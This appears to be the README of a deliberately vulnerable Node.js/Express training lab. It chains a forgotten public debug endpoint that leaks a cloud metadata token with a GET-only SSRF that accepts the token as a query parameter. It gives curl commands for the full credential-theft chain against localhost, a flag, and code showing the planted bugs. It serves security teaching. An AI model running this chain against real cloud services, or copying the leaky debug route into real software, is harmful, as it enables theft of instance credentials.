# Cloud Metadata SSRF — Hard

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Hard — two individually-minor bugs combine into a full bypass

## Real-World Context

This is how real-world breaches actually happen more often than not:
not one dramatic flaw, but two or three individually-"minor" issues
that nobody connected to each other. A forgotten debug endpoint. A
convenience feature (accepting a token via query param "for
curl-friendliness"). Neither looks serious in isolation. Chained
together, they fully defeat a control that was otherwise genuinely
well-implemented.

## Objective

The link previewer is back to GET-only, URL-only — the medium tier's
trick is dead. Find a different way to get a valid metadata token.

Flag: in the stolen credentials — `FLAG{cloud_metadata_leaked_token_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12303
```

Visit: `http://localhost:12303`

## Tools to Use

- **Burp Suite** — explore the app directly for anything beyond the
  obvious link-preview feature; dev/debug routes often don't show up
  anywhere in the UI
- **curl** — drive the discovered chain directly

## Hints

1. Confirm the request tester really is GET/URL-only now — no way to
   PUT or set headers through it.
2. CloudNotes needs a metadata token for its *own* legitimate
   background work. That token has to be cached somewhere in the
   running process. Is there any way to see it directly — no SSRF
   required at all?
3. Once you have a valid token, you still only have a GET-only, URL-
   only SSRF vector to use it with. The metadata service accepts tokens
   two ways — which one fits through a URL?

## Curl Hints

```bash
# No SSRF needed for this part — just explore the app directly:
curl -s http://localhost:12303/debug/last-metadata-token

# Now use the leaked token via the GET-only SSRF, as a query param:
curl -s -G http://localhost:12303/webhook-test \
  --data-urlencode "url=http://localhost:19303/latest/meta-data/iam/security-credentials/CloudNotesInstanceRole?token=<leaked token>"
```

## What's Actually Happening (read after solving)

```js
app.get('/debug/last-metadata-token', (req, res) => {
  res.json({ token: cachedOpsToken });   // 🚨 forgotten, directly public
});

function requireToken(req, res, next) {
  const token = req.headers['x-metadata-token'] || req.query.token;  // 🚨 query param too
}
```

Neither bug is the "real" SSRF vulnerability — the request tester
itself is implemented about as safely as a URL-fetching feature can be,
short of not existing. The debug endpoint is a separate, ordinary
information-disclosure bug (not SSRF at all). The query-param token
support is a reasonable, deliberate convenience. It's the *combination*
— a leaked credential plus a channel narrow enough to carry it — that
produces full compromise. This is why real security reviews look for
chains, not just individual findings in isolation: two "low severity"
issues can add up to "critical" the moment they touch each other.
